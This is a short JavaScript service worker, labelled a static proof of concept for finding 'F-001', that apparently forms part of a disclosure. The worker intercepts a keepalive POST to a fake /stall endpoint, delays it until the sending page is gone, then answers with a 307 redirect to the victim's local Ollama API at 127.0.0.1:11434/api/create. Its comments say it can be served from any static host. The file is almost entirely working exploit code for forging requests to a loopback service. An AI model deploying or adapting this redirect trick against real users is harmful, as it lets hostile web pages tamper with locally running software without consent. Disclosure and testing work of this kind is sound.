// F-001 static PoC — service worker.
//
// The attacker page does not need a dynamic server: this service worker plays the role of the
// attacker's /stall endpoint. It receives the same-origin keepalive POST, waits `d` ms (so the
// page has time to tear down the document that sent the request), then answers
// 307 Temporary Redirect to the victim's loopback Ollama /api/create.
//
// Serving the page from any static host (HTTPS) is enough.

self.addEventListener('install', (e) => self.skipWaiting());
self.addEventListener('activate', (e) => e.waitUntil(self.clients.claim()));

self.addEventListener('fetch', (e) => {
  const u = new URL(e.request.url);
  if (!u.pathname.endsWith('/stall')) return;

  const raw = parseInt(u.searchParams.get('d') || '1500', 10);
  const d = Math.max(0, Math.min(60000, Number.isFinite(raw) ? raw : 1500));

  e.respondWith(new Promise((resolve) => {
    setTimeout(() => resolve(new Response(null, {
      status: 307,
      headers: { 'Location': 'http://127.0.0.1:11434/api/create' }
    })), d);
  }));
});
